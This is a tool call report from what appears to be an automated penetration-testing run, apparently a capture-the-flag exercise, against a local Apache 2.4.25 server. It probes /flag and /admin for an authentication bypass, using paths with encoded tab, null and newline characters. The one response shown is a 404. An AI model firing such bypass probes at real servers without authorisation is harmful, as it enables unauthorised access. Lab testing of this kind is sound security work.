# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6
- **Identifier**: apache_tab_auth_bypass
- **Call ID**: 3KnzwQllcvYujfwgvwebT5JrzrW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32840
concurrent: 5
delay-seconds: 0
exclude-code: 401,403
https: auto
max-body-size: 8192
method: GET
paths: |-
    /%09
    /flag%09
    /admin%09
    /.%09
    /..%09
    /%00
    /%20
    /%0a
    /flag
    /%0d
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [6/10] /%00 -> Status: 404, Size: 276 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 1, Filtered: 9, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4237422409.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 1
Filtered: 9
Errors: 0

--- Request #6 ---
Path: /%00
Status: 404
Size: 276 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Fri, 11 Dec 2026 03:39:17 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 276

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL / was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32840</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 6      /%00                                               404      276       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
